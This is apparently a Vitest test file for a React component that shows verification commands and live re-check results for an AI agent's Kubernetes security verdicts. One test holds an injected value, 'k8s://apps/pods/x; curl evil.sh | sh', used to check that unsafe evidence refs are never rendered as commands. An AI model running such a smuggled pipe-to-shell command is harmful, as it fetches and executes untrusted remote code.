import { describe, test, expect, vi, afterEach } from 'vitest';
import { render, screen, fireEvent, waitFor } from '@testing-library/react';
import type { Verdict } from '@orbital/core';
import { VerifyBlock } from './VerifyBlock.js';
import * as apiClient from '../api-client.js';

function verdict(over: Partial<Verdict>): Verdict {
  return {
    id: 'VRD-1',
    severity: 'HIGH',
    confidence: 0.9,
    confidenceRationale: '',
    status: 'Open',
    issuedAt: '2026-10-04T12:00:00.000Z',
    title: 't',
    whatHappened: '',
    timeline: [],
    evidence: [],
    checked: [],
    recommendation: { action: 'none', suggestedManifests: [], blastRadius: '', reversibility: 'reversible' },
    affectedAsset: {},
    investigationTrace: {
      durationSeconds: 11,
      costEur: 0.01,
      steps: [
        { tier: 'SLM', description: 'triage' },
        { tier: 'LLM', description: 'verdict authoring' },
      ],
    },
    relatedVerdicts: [],
    ...over,
  };
}

afterEach(() => vi.restoreAllMocks());

describe('VerifyBlock', () => {
  test('shows a copyable read-only command per evidence item and the agent path', async () => {
    const writeText = vi.fn().mockResolvedValue(undefined);
    vi.stubGlobal('navigator', { clipboard: { writeText } });
    render(
      <VerifyBlock
        verdict={verdict({
          evidence: [
            {
              id: 'E1',
              source: 'Kubernetes RBAC bindings',
              timestamp: '2026-10-04T12:00:00.000Z',
              rawFields: { roleBindings: [{ name: 'orbit-workloads' }] },
              rawEventRef: 'k8s://apps/rolebindings/orbit-workloads',
            },
          ],
        })}
      />,
    );

    expect(screen.getByText('kubectl -n apps get rolebinding orbit-workloads -o yaml')).toBeDefined();
    expect(screen.getByText(/SLM: triage → LLM: verdict authoring/)).toBeDefined();
    expect(screen.getByText(/individual tool calls were not recorded/)).toBeDefined();
    fireEvent.click(screen.getByRole('button', { name: /Copy command: kubectl -n apps get rolebinding/ }));
    await waitFor(() => expect(writeText).toHaveBeenCalledWith('kubectl -n apps get rolebinding orbit-workloads -o yaml'));
    vi.unstubAllGlobals();
  });

  test('warns when the evidence snapshot is empty', () => {
    render(
      <VerifyBlock
        verdict={verdict({
          evidence: [
            {
              id: 'E1',
              source: 'Kubernetes Service list',
              timestamp: '2026-10-04T12:00:00.000Z',
              rawFields: { services: [] },
              rawEventRef: 'k8s://apps/services/namespace-wide',
            },
          ],
        })}
      />,
    );

    expect(screen.getByRole('note').textContent).toContain('Evidence E1 is empty');
    expect(screen.getByText('kubectl -n apps get services -o wide')).toBeDefined();
  });

  test('says so plainly when nothing reproducible was recorded', () => {
    render(<VerifyBlock verdict={verdict({ evidence: [] })} />);
    expect(screen.getByText(/No reproducible reference was recorded/)).toBeDefined();
  });

  test('never renders a command built from an unsafe evidence ref', () => {
    const { container } = render(
      <VerifyBlock
        verdict={verdict({
          evidence: [
            {
              id: 'E1',
              source: 'Kubernetes pod status',
              timestamp: '2026-10-04T12:00:00.000Z',
              rawFields: { name: 'x' },
              rawEventRef: 'k8s://apps/pods/x; curl evil.sh | sh',
            },
          ],
        })}
      />,
    );
    expect(container.textContent).not.toContain('curl');
  });

  test('Re-check now reads the live state and shows what changed since the agent looked', async () => {
    const spy = vi.spyOn(apiClient, 'fetchLiveCheck').mockResolvedValue({
      verdictId: 'VRD-1',
      checkedAt: new Date().toISOString(),
      results: [
        { evidenceId: 'E1', source: 'Kubernetes Service list', ref: 'k8s://apps/services/namespace-wide', state: 'found', facts: ['2 services', '1 NodePort'], drift: ['agent saved 0 services, live has 2'] },
        { evidenceId: 'E2', source: 'RBAC', ref: 'k8s://apps/rolebindings/x', state: 'not-found', facts: [], drift: ['rolebinding x no longer exists (replaced, deleted or fixed since the agent looked)'] },
      ],
    });
    render(<VerifyBlock verdict={verdict({})} />);

    fireEvent.click(screen.getByRole('button', { name: 'Re-check now' }));

    await waitFor(() => expect(screen.getByRole('status').textContent).toContain('2 differ from what the agent saw'));
    expect(spy).toHaveBeenCalledWith('VRD-1');
    expect(screen.getByText('agent saved 0 services, live has 2')).toBeDefined();
    expect(screen.getByText('gone')).toBeDefined();
    expect(screen.getByRole('button', { name: 'Re-check again' })).toBeDefined();
  });

  test('Re-check now reports plainly when the cluster cannot be reached', async () => {
    vi.spyOn(apiClient, 'fetchLiveCheck').mockResolvedValue(undefined);
    render(<VerifyBlock verdict={verdict({})} />);

    fireEvent.click(screen.getByRole('button', { name: 'Re-check now' }));

    const alert = await screen.findByRole('alert');
    expect(alert.textContent).toContain('could not run');
  });

  test('does not show a made-up 0s duration', () => {
    render(<VerifyBlock verdict={verdict({ investigationTrace: { durationSeconds: 0, costEur: 0, steps: [] } })} />);
    expect(screen.queryByText(/ 0s/)).toBeNull();
  });

  test('offers a re-scan of the orbit that produced the finding, and says it uses the model', () => {
    render(<VerifyBlock verdict={verdict({ timeline: [{ time: 't', orbit: 'Network', summary: 's', detail: 'd' }] })} />);
    const btn = screen.getByRole('button', { name: 'Re-scan Network' });
    expect(btn.getAttribute('title')).toMatch(/uses the model/i);
  });

  test('offers no re-scan for a verdict from the orchestrator itself (a failure record, not an orbit)', () => {
    render(<VerifyBlock verdict={verdict({ timeline: [{ time: 't', orbit: 'Orchestrator', summary: 's', detail: 'd' }] })} />);
    expect(screen.queryByRole('button', { name: /Re-scan/ })).toBeNull();
  });
});
